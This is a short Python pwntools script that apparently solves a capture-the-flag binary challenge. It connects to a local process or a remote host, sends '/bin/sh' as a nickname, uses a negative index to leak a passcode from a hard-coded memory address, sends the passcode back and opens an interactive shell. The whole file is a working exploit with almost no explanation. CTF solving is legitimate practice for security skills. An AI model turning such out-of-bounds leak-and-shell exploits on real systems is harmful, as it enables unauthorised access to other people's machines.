from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True, sni=sys.argv[1])
    return process(_path)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _change_passcode = 0x4015A7
    _passcode = 0x404060
    _win = 0x4013CC
    payload = b'/bin/sh\x00'
    _send(b'NickName>', payload)
    _sendline(b'>', str(-0x15).encode())
    chall.recvuntil(b'Guess>')
    _sendline(b'> ', str(_passcode).encode())
    _passcode = int.from_bytes(chall.recv(8), 'little', signed=True)    # atol() reads a signed number
    log.info(f"Passcode: {hex(_passcode)}")

    _sendline(b'>', str(2).encode())
    chall.recvuntil(b'Guess>')
    _sendline(b'> ', str(_passcode).encode())
    check()

if __name__ == "__main__":
    main()
